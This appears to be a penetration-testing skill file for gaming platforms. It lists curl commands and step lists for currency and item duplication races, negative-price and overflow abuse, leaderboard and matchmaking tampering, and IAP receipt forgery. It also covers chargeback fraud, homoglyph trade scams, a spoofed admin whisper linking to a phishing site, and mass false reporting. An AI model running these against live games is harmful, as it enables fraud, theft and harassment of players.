---
name: gaming-virtual-economy
aliases: ["gaming-virtual-economy"]
category: archetypes
description: Gaming and virtual economy platform archetype — in-game currency manipulation, item duplication, marketplace arbitrage, matchmaking abuse, leaderboard manipulation, and anti-cheat bypass vectors
depends_on: [business-logic-mapper]
---

# Gaming & Virtual Economy Platform Archetype

Gaming platforms operate real economies with virtual currency, tradeable items, and real-money marketplaces. Every game mechanic that creates, destroys, or transfers value is a financial primitive. The difference from fintech is that game developers rarely think of themselves as building financial systems — but the exploit economics are identical: find where value is created from nothing (inflation attack), destroyed improperly (theft), or transferred without authorization (account takeover).

## The Virtual Economy Model

```
┌──────────────────────────────────────────────────┐
│ Currency & Assets                                 │
│ - Soft currency (earnable), hard currency (bought)│
│ - Items (consumable, durable, tradeable, bound)   │
│ - NFTs / blockchain assets (if web3)              │
├──────────────────────────────────────────────────┤
│ Economy Mechanics                                 │
│ - Sources (drops, rewards, crafting, purchase)    │
│ - Sinks (vendors, repairs, taxes, fees)           │
│ - Transfer (player-to-player, marketplace, gifting)│
├──────────────────────────────────────────────────┤
│ Game Systems                                      │
│ - Matchmaking, leaderboards, achievements         │
│ - Quests, events, seasons, battle passes          │
│ - Anti-cheat, moderation, reporting               │
├──────────────────────────────────────────────────┤
│ Real-Money Layer                                  │
│ - In-app purchases, subscriptions, battle passes  │
│ - Player marketplace (Steam Market, etc.)          │
│ - Esports betting, skin gambling (if applicable)  │
└──────────────────────────────────────────────────┘
```

## Phase 1: Currency & Asset Manipulation

### Currency Creation (Inflation Attacks)

```bash
# Duplicate currency via race condition
# 1. Initiate transfer from A to B
# 2. Simultaneously spend the same currency from A on vendor item
# 3. If not atomic: B receives currency AND A spends it → duplication

# Test: Race transfer against spend
curl -X POST https://target.com/api/transfer \
    -d '{"to": "player_b", "amount": 1000, "currency": "gold"}' &
curl -X POST https://target.com/api/vendor/buy \
    -d '{"item_id": 42, "currency": "gold", "amount": 1000}' &
wait
# Check: does player_b receive 1000 gold AND player_a buy the item?
# If yes → 1000 gold duplicated

# Negative value creation
# Sell item for -1 gold → buyer receives 1 gold (negative price becomes income)
curl -X POST https://target.com/api/marketplace/list \
    -d '{"item_id": 99, "price": -1000, "currency": "gold"}'

# Overflow in reward calculations
# Complete quest with overflow bonus: reward = base_reward * multiplier
# base_reward = 100, multiplier = 999999999999
# → overflow → tiny or negative reward → but the overflow wrapper might give 0
# → Try wrapping around to max value
```

### Item Duplication

```bash
# Duplication via trade cancellation
# 1. Player A initiates trade with Player B: A offers item X
# 2. Player B accepts → item X moves to B
# 3. Player A cancels (or connection drops) during the acceptance window
# 4. If cancellation returns item to A but B already has it → duplication

# Duplication via stack splitting
# 1. Have a stack of 2 items
# 2. Split stack: move 1 item to slot A, 1 item to slot B
# 3. Race: split and use simultaneously
# 4. If both succeed → 3 copies from original 2

# Duplication via mail/gift system
# 1. Send item to another player via mail
# 2. Delete the sending character before mail is claimed
# 3. Restore character via support ticket → item restored
# 4. Claim mail on recipient → item also received

# Duplication via rollback
# 1. Trade valuable item to another account
# 2. Initiate chargeback on real-money purchase used to acquire item
# 3. If system rolls back purchase but doesn't track downstream trades → item exists in two places
```

### Asset Type Confusion

```bash
# Bound vs unbound item manipulation
# "Bound" items can't be traded. Test if you can unbind them:
curl -X PUT https://target.com/api/inventory/items/99 \
    -d '{"bound": false}'

# Consumable durability manipulation
# Consumable item with 1 use → change durability to -1 (infinite uses)
curl -X PUT https://target.com/api/inventory/items/99 \
    -d '{"durability": -1}'

# Cosmetic → functional conversion
# Skin/visual item: modify to have game-affecting stats
curl -X PUT https://target.com/api/inventory/items/99 \
    -d '{"type": "weapon", "damage": 9999}'
```

## Phase 2: Marketplace & Trading Exploitation

### Auction House Manipulation

```bash
# Bid cancellation timing attack
# 1. Bid 1000 gold on item (current bid: 500)
# 2. Auction ending in 3 seconds
# 3. Cancel bid at 2 seconds
# 4. If cancellation processes after auction ends → win at 500, bid returned
# → Paid 500 gold, got 1000 gold back from cancelled bid

# Minimum bid manipulation
# Auction with min bid 100, buyout 1000
# Bid 0 or negative → does it accept?
curl -X POST https://target.com/api/auction/123/bid \
    -d '{"amount": 0}'

# Bid your own auction to inflate price, cancel winning bid, bid again
# (Shill bidding — automated detection bypass)
```

### Cross-Server / Cross-Shard Arbitrage

```bash
# Different servers have different economies
# Buy low on Server A, transfer character/items to Server B, sell high
# If server transfers are free/cheap → unlimited arbitrage

# Currency exchange rate manipulation
# Game has: Gold ↔ Gems exchange (player-driven)
# 1. List 1 Gem for 1,000,000 Gold (extreme rate)
# 2. Buy from yourself on alt account
# 3. Now the "market rate" shows 1 Gem = 1,000,000 Gold
# 4. Game systems using this rate now massively overvalue Gems

# Cross-game item valuation
# If items from Game A can be traded for items in Game B (same publisher ecosystem)
# Exploit value differences between games
```

### Trade Window Manipulation

```bash
# Item swap during trade confirmation
# 1. Offer valuable item in trade window
# 2. Other player offers their item
# 3. Rapidly swap your item for worthless item
# 4. Other player confirms without re-checking → loses item

# Trade with NPC using player trade API
# Can you initiate a "trade" with an NPC using the player-to-player trade API?
# NPCs may have different validation logic

# Multi-step trade with rollback at each step
# 1. Trade item for currency
# 2. Rollback the item acquisition (chargeback)
# 3. Keep currency, lose item (which was acquired via rolled-back purchase)
```

## Phase 3: Matchmaking & Competitive Integrity

### Rank Manipulation

```bash
# Win-trading: two accounts alternately surrender to boost one account
# Detectable via match history pattern

# Matchmaking parameter injection
curl -X POST https://target.com/api/matchmaking/queue \
    -d '{"mode": "ranked", "desired_rank": "bronze", "actual_mmr": 3000}'
# If server trusts client-provided MMR → matched against bronze players despite being diamond

# Region/server manipulation for easier matches
curl -X POST https://target.com/api/matchmaking/queue \
    -d '{"region": "oce", "preferred_server": "low_population"}'
# Low-population servers have weaker matchmaking constraints
```

### Leaderboard Exploitation

```bash
# Score submission manipulation
curl -X POST https://target.com/api/leaderboard/submit \
    -d '{"score": 999999999, "level": 1, "time": 0}'

# Time manipulation for speed runs
# Submit score with impossible completion time
curl -X POST https://target.com/api/leaderboard/submit \
    -d '{"score": 1000, "completion_time_ms": 1}'

# Negative score to wrap around unsigned integer
curl -X POST https://target.com/api/leaderboard/submit \
    -d '{"score": -1}'
# If stored as unsigned int → -1 becomes 4294967295 → #1 on leaderboard

# Duplicate score submissions
# Race condition: submit same run multiple times simultaneously
for i in $(seq 1 100); do
    curl -X POST https://target.com/api/leaderboard/submit \
        -d '{"score": 5000, "run_id": "same_run_123"}' &
done
wait
# Check: does the score count 100 times instead of once?
```

### Anti-Cheat Bypass

```bash
# Client-side anti-cheat vs server-side validation
# Test: Does the server re-validate game actions?
# 1. Modify client to send impossible actions
# 2. Move through walls, instant kill, infinite ammo, teleport
# 3. If server accepts → no server-side validation

# Replay/spectate data leakage
# Replay files often contain full game state — all player positions, loadouts, etc.
# Parse replays for competitive advantage or data mining

# Packet manipulation between client and server
# Encrypted? Protobuf/JSON? Signed? Anti-tamper checksums?
```

## Phase 4: Event & Reward System Abuse

### Quest & Achievement Exploitation

```bash
# Quest progress manipulation
curl -X PUT https://target.com/api/quests/quest_123/progress \
    -d '{"progress": 999, "required": 100}'

# Quest reward claiming race
# Complete quest, claim reward, then race to claim again before completion flag set
curl -X POST https://target.com/api/quests/quest_123/claim &
curl -X POST https://target.com/api/quests/quest_123/claim &
wait

# Repeatable quest with no cooldown enforcement
while true; do
    curl -X POST https://target.com/api/quests/daily_reward/claim
    sleep 0.1
done
# If cooldown only checked client-side → infinite rewards

# Event currency carrying over
# Event ends, event currency should expire
# Does the API still accept the old event currency?
curl -X POST https://target.com/api/shop/buy \
    -d '{"item_id": 42, "currency": "halloween_2023_tokens", "amount": 100}'
```

### Battle Pass & Season Pass Exploitation

```bash
# Tier skipping via API
curl -X PUT https://target.com/api/battlepass/tier \
    -d '{"tier": 100}'

# Purchase battle pass, claim rewards, refund battle pass
# 1. Buy premium battle pass
# 2. Claim all premium rewards up to current tier
# 3. Initiate refund/chargeback
# 4. Do rewards remain? Does the pass revert?

# Season migration exploitation
# Season 1 ending: items worth 100 gold each
# Season 2 starting: same items worth 200 gold (inflation)
# Accumulate in Season 1, sell in Season 2
```

### Limited-Time Event Exploitation

```bash
# Time zone manipulation for event windows
# Event: "Double XP from 12:00-14:00 UTC"
# Change device timezone to extend the window
# Client sends timestamp → does server trust it?

# Event item duplication during grace period
# Event ends, items should be removed
# During the "grace period" between event end and server cleanup:
# Trade event items to another account → items survive cleanup
```

## Phase 5: Social & Multiplayer Attack Vectors

### Chat & Social Exploitation

```bash
# Chat-based item linking
# Link an item in chat that looks like a rare item but is actually common
# Item link format: [item:12345:rarity:legendary]
# Modify the rarity parameter: [item:12345:rarity:common]
# → Scam: show legendary item in trade, actually trading common item with same icon

# Friend/guild permission escalation
curl -X PUT https://target.com/api/guild/123/members/456 \
    -d '{"role": "leader"}'
# Normal member promoting themselves to guild leader

# Whisper/message spoofing — send message appearing to be from admin
curl -X POST https://target.com/api/chat/whisper \
    -d '{"from": "System", "to": "victim", "message": "Verify your account at phishing-site.com"}'
```

### Griefing & Harassment Vectors

```bash
# Report system abuse — mass report a player to trigger automatic ban
for i in $(seq 1 100); do
    curl -X POST https://target.com/api/report \
        -d '{"reported_player": "victim", "reason": "cheating", "match_id": "fake_match_'"$i"'"}' &
done

# Trade scam via similar-looking items
# Item with identical icon but different stats — rename to match valuable item name
# Game allows Unicode in item names: "Excalibur" vs "Exсаlibur" (Cyrillic 'с')
```

## Phase 6: Real-Money Intersection

### IAP Manipulation

```bash
# In-app purchase receipt forgery
# 1. Make legitimate purchase → capture receipt
# 2. Replay receipt with modified fields (price, item, quantity)
curl -X POST https://target.com/api/iap/verify \
    -d '{"receipt": "...", "product_id": "premium_bundle", "price": 0}'
# If server doesn't verify receipt with Apple/Google → forgery works

# Platform-specific price exploitation
# App Store: Tier 1 = $0.99 USD
# Turkey App Store: Tier 1 = ₺16.99 ≈ $0.52 USD
# Use Turkish Apple ID to buy at lower price
```

### Loot Box / Gacha Exploitation

```bash
# Probabilistic manipulation
# If loot box results are determined client-side → always get rare items
# If seed is predictable (timestamp, user ID) → calculate when to open

# Pity timer manipulation
# "Guaranteed rare after 50 opens"
# Manipulate the counter:
curl -X PUT https://target.com/api/gacha/counter \
    -d '{"opens": 49}'
# Next open = guaranteed rare

# Refund gambit
# 1. Buy 100 loot boxes
# 2. If bad results → chargeback
# 3. If good results → keep
# Expected value becomes positive
```

## Testing Methodology

### Currency & Assets
- [ ] Duplication: race withdrawal against transfer
- [ ] Negative values: price, quantity, balance
- [ ] Overflow: quantity, price, reward multiplier
- [ ] Type confusion: bound→unbound, consumable durability
- [ ] Cross-account asset merging

### Marketplace
- [ ] Bid/listing cancellation race
- [ ] Cross-server/cross-shard arbitrage
- [ ] Minimum/maximum price boundaries
- [ ] Commission calculation manipulation
- [ ] Trade window item swapping

### Competitive Systems
- [ ] Matchmaking parameter injection
- [ ] Leaderboard score manipulation
- [ ] Win-trading/boosting detection bypass
- [ ] Anti-cheat bypass (client vs server validation)

### Events & Rewards
- [ ] Quest progress manipulation
- [ ] Reward claim race condition
- [ ] Daily/weekly reset timing attacks
- [ ] Event currency carryover after expiration
- [ ] Battle pass tier manipulation

### Real-Money
- [ ] IAP receipt forgery/replay
- [ ] Platform price arbitrage
- [ ] Refund without item removal
- [ ] Loot box probability/seed manipulation

## Validation

- **Currency duplicated**: Same currency spent twice or balance exceeds legitimate total
- **Item duplicated**: Two copies of a unique/single item exist
- **Free purchase**: Item acquired at $0 or negative price
- **Leaderboard poisoned**: Illegitimate score accepted at #1
- **IAP bypass**: Premium content unlocked without payment

## Pro Tips

1. Every "create currency" mechanic (quest rewards, drops, event rewards) is an inflation vector — test race conditions on claiming
2. Item duplication is the holy grail of game exploits — every transfer/cancel/rollback flow is a candidate
3. Game clients are in hostile territory (player's device) — NEVER trust client-provided validation. Test what happens when the client lies.
4. Bound/unbound item state transitions are the most common asset type confusion — test every path that changes item state
5. The refund/chargeback flow is the #1 real-money exploit vector — test what happens to in-game items after a refund
6. Leaderboard score submissions must be server-validated — impossible scores (negative time, impossibly fast completion) indicate client-trust
7. Cross-server economies create arbitrage opportunities — if items/currency can move between servers with different economies, profit
8. Game exploits scale exponentially with automation — a 1-cent exploit automated 100,000 times/hour is a $2,400/day vulnerability
